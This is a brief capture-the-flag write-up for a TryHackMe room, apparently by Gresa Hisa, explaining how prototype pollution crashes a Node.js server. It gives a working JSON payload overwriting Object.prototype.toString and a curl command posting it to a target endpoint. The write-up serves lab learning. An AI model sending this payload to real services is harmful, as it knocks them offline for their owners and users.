# Prototype Pollution → Denial of Service (Node.js)

**Platform:** TryHackMe · **Vuln:** prototype pollution crashing a Node server

## Mechanism
Pollute `Object.prototype.toString` (and `toLocaleString`) so it's no longer a
function. When the server internally calls `.toString()` on any object → `TypeError`
→ crash.

```json
{ "__proto__": { "toString": 1, "toLocaleString": 1 } }
```

## Delivery
Needs the correct **POST** endpoint that accepts JSON (port 5000 in this room).
```bash
curl -s -X POST http://TARGET-IP:5000/REAL-ENDPOINT \
  -H "Content-Type: application/json" \
  --data '{"__proto__":{"toString":1}}'
```

## Gotchas
- `/friend/1` only handled GET (`Cannot POST`) — wrong route. Find the real
  JSON POST route via DevTools Network tab while submitting a form
  ("Recommend Activity" / "Clone Album").
- Flags shown in the task description are **example placeholders**, not your
  dynamically generated flag — read it from `getFlag.php` after the crash.

---

<div align="center">

**Author / Gresa Hisa**

</div>
